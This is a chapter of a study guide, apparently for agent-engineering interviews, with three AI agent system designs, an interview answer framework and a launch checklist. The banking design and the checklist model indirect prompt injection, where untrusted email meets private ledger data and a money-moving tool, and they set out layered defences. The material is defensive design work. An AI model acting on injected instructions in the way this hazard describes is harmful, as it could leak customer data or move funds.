    CI --> PR["Draft / Ready PR + Full OTel Replay Trace"]
```

2. **Eval, Failure Modes & Blast-Radius Controls:**
   - **ACI & Context:** Enforce `old_str -> new_str` surgical edits with immediate `<3 s` `tree-sitter`/LSP diagnostics; delegate broad codebase searches to read-only explore subagents so the main edit context stays `<60k` cached tokens.
   - **Protected Paths:** Deterministic pre-push hook inside the host proxy rejects pushes touching `.github/workflows/`, `CODEOWNERS`, or deployment secrets unless explicitly elevated by human repo admins.
   - **Quality Gate:** Offline CI benchmarked on tenant-representative `SWE-bench Verified` + internal bug-fix suite (`pass^3`), plus online tracking of **PR Merge Rate without Human Rework** (north-star metric).

---

### System Design 2 · High-Stakes Regulated Customer Remediation Agent (FinTech / Banking)

**Prompt:** *Design an autonomous dispute & fee-remediation agent handling `50,000` daily banking inquiries across email and in-app chat under strict PCI/SOC 2 compliance, indirect prompt injection threats, and zero tolerance for double-credits.*

1. **Forcing Constraints & Architecture:**
   - **Lethal Trifecta Hazard:** Inbound emails are untrusted (`Leg 2`) while core ledger APIs hold private PII (`Leg 1`) and `issue_ledger_credit` mutates real money (`Leg 3`).
   - **Privilege-Separated Pipeline:**
     1. **Ingress PII Vault + Delegated Token Binding:** Authenticate caller session (`JWT sub` exchanged via `RFC 8693` / Entra `OBO`) or restrict unauthenticated email channel strictly to **draft-only / zero-egress** until authenticated in-app; tokenize PAN/SSN strings at the gateway.
     2. **Tool-Less Quarantined Extractor (`Q-LLM`):** Parses dispute email into a closed `Pydantic` schema (`DisputeCategory` enum, `claimed_transaction_id`, `customer_reason_code`) with **zero tool access**.
     3. **Deterministic Ledger & Policy Engine (`Python + OPA/Cedar`):** Fetches transaction + 12-month fee history via delegated `RFC 8693` / `OBO` token, computes `eligible_refund_cents` in pure deterministic code (never LLM math!), and checks fraud velocity scores.
     4. **Tiered Execution:** `0 cents` → explain policy; `<= $25` & clean fraud score → execute ledger credit with `Idempotency-Key = sha256(dispute_id + ":credit_v1")`; `$25–$250` → LangGraph `interrupt()` queue for 1-click specialist sign-off bound to `sha256(canonical_args)`; `>$250` → immediate human fraud escalation.

```mermaid
flowchart LR
    IN["Authenticated Dispute + Inbound Message"] --> QLLM["Quarantined Extractor Q-LLM (Zero Tools, Closed Enum Schema)"]
    QLLM --> LEDGER["Delegated Read: Core Banking Ledger + Prior Credits"]
    LEDGER --> OPA{"Deterministic Policy & Fraud Engine (OPA + Python Math)"}
    OPA -->|"<= $25 & Policy Eligible"| COMMIT["Idempotent Ledger Credit (key = sha256(dispute_id))"]
    OPA -->|"$25 - $250"| HITL["Durable interrupt() Specialist Approval Card"]
    OPA -->|"> $250 or Velocity Alert"| FRAUD["Human Specialist Queue"]
    HITL -->|"Signed Hash Match"| COMMIT
    COMMIT --> RECEIPT["Verified Receipt State -> Grounded Customer Reply + Audit Log"]
```

2. **Eval, Failure Modes & Blast-Radius Controls:**
   - **Receipt-Grounded Synthesis:** Final reply node physically cannot emit a `"credited"` template unless `state.verified_ledger_tx_id` is populated by `COMMIT`.
   - **Rollout:** Mandatory 14-day `SHADOW_ONLY` comparison against human dispute specialists (`target <0.5%` false-positive credit diff) + `<5 s` `AUTONOMY_MODE` kill switch + immutable SOC 2 event-sourced audit table.

---

### System Design 3 · Low-Latency (`<500 ms`) Realtime Voice Field-Support Agent

**Prompt:** *Design a hands-free voice agent for field telecom/HVAC technicians troubleshooting live hardware over cellular connections, capable of looking up wiring manuals and logging work-order status safely while speaking naturally under `<500 ms` turn latency.*

1. **Forcing Constraints & Post-Endpointing Latency Math (`< 500 ms` System Response Budget):**
   - **Transport:** HTTP request/response (`TCP + TLS` setup + buffered upload) blows `300 ms` before inference starts → use **WebRTC** over UDP (`Opus` audio frames every `20 ms`, client/edge `VAD` + semantic turn-detection).
   - **Post-VAD Endpointing Budget Allocation** *(note: `VAD` silence hangover adds `~150–300 ms` after the last spoken phoneme plus `~20–40 ms` client playout jitter buffer on top; semantic turn-detectors trim hangover by predicting turn completion prosodically)*:
     - Network RTT + WebRTC ingress framing: **`~60 ms`**
     - Streaming `ASR` finalization post-endpoint: **`~90 ms`**
     - Fast Cached-Prefix Worker LLM `TTFT` (compact `<8k` context, regional co-location): **`~160 ms`**
     - Streaming `TTS` first-audio-chunk synthesis (`sentence/clause chunking` on first `6–8` tokens): **`~110 ms`**
     - **Post-endpointing compute + network total:** `60 + 90 + 160 + 110 =` **`~420 ms`** (keeping perceived turn gap tight alongside semantic endpointing!).

```mermaid
flowchart LR
    TECH["Field Tech Headset (WebRTC Opus 20ms Frames)"] <--> EDGE["Voice Gateway (VAD + Barge-In Cancel + Streaming ASR)"]
    EDGE <--> FAST["Fast Conversational Loop (<450ms TTFT+TTS Streaming)"]
    FAST -->|"Async Filler ('Checking diagram 4B...') + Task Spawn"| SLOW["Async Grounding Worker (Hybrid Manual RAG + Work-Order MCP)"]
    SLOW -->|"Verified Spec / Interrupt Readback"| FAST
    SLOW --> GATE{"Voice Write Confirmation ('Say CONFIRM PART 99')"}
    GATE -->|"Confirmed + Idempotent"| ERP["Commit Work-Order Update"]
```

2. **Dual-Speed ("Fast Talker / Slow Thinker") Tool Pattern & Safety:**
   - **Never block the `<500 ms` voice loop on a `2.5 s` hybrid RAG search or ERP call:** The fast loop immediately streams a grounded conversational acknowledgment (*"Pulling up the Carrier 48TC voltage table now..."*) while dispatching the slow retrieval/tool task asynchronously and injecting verified specs into the next clause.
   - **Barge-In & State Truncation:** If `VAD` detects the technician speaking mid-playback (`"Wait, that's the 240-volt model!"`), immediately cancel outbound `TTS` buffers **and truncate the assistant's transcript to the exact audio timestamp actually heard by the user** so context reflects reality!
   - **Noisy-Channel Voice Mutation Guard:** Background compressor noise causes `ASR` homophone errors (`"fifteen"` vs `"fifty"`). Require **explicit verbal read-back + confirmation phrase** (*"Logging 15 psi on unit 4—say Confirm to save"*) plus deterministic work-order range bounds before committing any mutation.

---

## How to Answer Like a Staff FDE

Whenever an interviewer asks *"How would you build an agent for X?"*, run this **5-Beat Staff FDE Spine** in order—never jump straight to naming a framework (`"I'd use LangGraph and Pinecone"`):

1. **Name the Forcing Constraints & Numbers First (60 s):** Quantify latency budget (`<500 ms` post-endpointing voice vs. `15 min` async PR), blast radius (`read-only` vs. `$250` financial write), untrusted input exposure (`Lethal Trifecta` / `Rule of Two`), and compound step math ($p^k$).
2. **Draw the Simplest Deterministic Spine + Bounded Agent Seam (3 min):** Show what stays **100% deterministic code** (hydration, delegated auth `RFC 8693` / `OBO`, schema/SQL `EXPLAIN` gates, math, idempotency) and isolate stochastic LLM reasoning to the exact unstructured step that requires it.
3. **Define the Eval Harness & Promotion Ladder Before Tuning (2 min):** Name your `Golden 50` real-world dataset, deterministic state/code graders, `pass^3` consistency gate, and `SHADOW_ONLY` human-action diff criteria.
4. **Walk Concrete Failure Modes (2 min):** Call out KV-cache prefix invalidation, context rot, duplicate writes on `HTTP 504` retries, silent RAG fan-out/aggregation hallucinations, and upstream `5xx` masking.
5. **Close with Blast-Radius & Day-2 Governance (2 min):** Specify per-run circuit breakers (`max_steps`, `max_usd`), `CaMeL` / `OPA` policy interceptors, `SHA-256`-bound `interrupt()` approvals, and a rehearsed `<5 s` runtime Kill Switch.

**Do:**
- Commit to a concrete default architecture and state the exact cost you accept in exchange.
- Cite how you **verify** claims on the wire (`cache_read_input_tokens`, `EXPLAIN (FORMAT JSON)`, `mcp-inspector`, `OTel` spans).
- Separate *syntactic validity* (`strict: true`) from *semantic truth* and *authorization* (`OBO` + `OPA`).

**Don't:**
- Propose a 6-agent conversational swarm before proving why 1 deterministic workflow + 1 bounded worker fails.
- Put security rules, tenant `user_id` filters, or refund ceilings in system-prompt prose.
- Quote `pass@k` (`k > 1`) or `1–10` judge vibes as an enterprise production SLA.

---

## ✅ Final Pre-Production Launch Checklist

🔴 hard blocker · 🟠 verify & document exception in ADR

- [ ] 🔴 **Architecture:** Deterministic orchestration owns control flow where steps are known; every agent loop enforces hard `max_steps`, `max_usd`, `max_wall_seconds`, and `max_identical_calls` circuit breakers.
- [ ] 🔴 **KV-Cache & Context:** `[System Prompt + Sorted Tool Schemas]` is byte-identical across turns (`>80%` cache hit rate on multi-turn runs); active tool catalog per node stays `<=25` tools; compaction preserves pinned user constraints and `tool_use`/`tool_result` pairs.
- [ ] 🔴 **Security & Identity:** Lethal Trifecta & Rule of Two mapped; `user_id` removed from LLM tool schemas in favor of **OAuth 2.0 Token Exchange (`RFC 8693` + `RFC 8707` `aud`) or Entra `OBO` + DB `RLS`**; MCP tool catalogs pinned by canonical `SHA-256`; chat UI ships `CSP: img-src 'self' data:`; outbound URL tools traverse a resolved-IP SSRF-safe egress proxy.
- [ ] 🔴 **Mutations & Durability:** Every write carries a deterministic step-persisted `Idempotency-Key`; business/financial limits live in unit-tested `Python` / `OPA` / `Cedar` code; high-blast-radius writes require hash-bound `interrupt()` human sign-off.
- [ ] 🔴 **Evals & Shadow Gate:** `Golden 50` + adversarial injection suite runs in CI (`pass^3` tracked on pinned dated model IDs); live `SHADOW_ONLY` diffing completed with `<2%` false-positive action diff and `0` policy violations.
- [ ] 🔴 **Day-2 Operations:** OpenTelemetry `gen_ai.*` traces + append-only compliance audit ledger wired; `<5 s` runtime **Kill Switch** (`SHADOW_ONLY` / `DISABLED`) and `SEV-1` compensation runbook rehearsed live by on-call engineers.
- [ ] 🟠 **Cost & Latency Optimization:** Model cascading active across clean stage boundaries (`Flash`/`Haiku` router → primary worker → verifier escalator); parallel tool calls enabled for independent reads.
- [ ] 🟠 **Organizational Continuity:** Architecture trade-offs recorded in immutable `ADR`s and weekly production trace-review rotation staffed by a named domain owner.

---

**Previous:** [11 · The FDE Field Playbook, ADRs, Runbooks & Case Studies ←](11-fde-playbook-and-production-case-studies.md) | **Index:** [README](README.md)
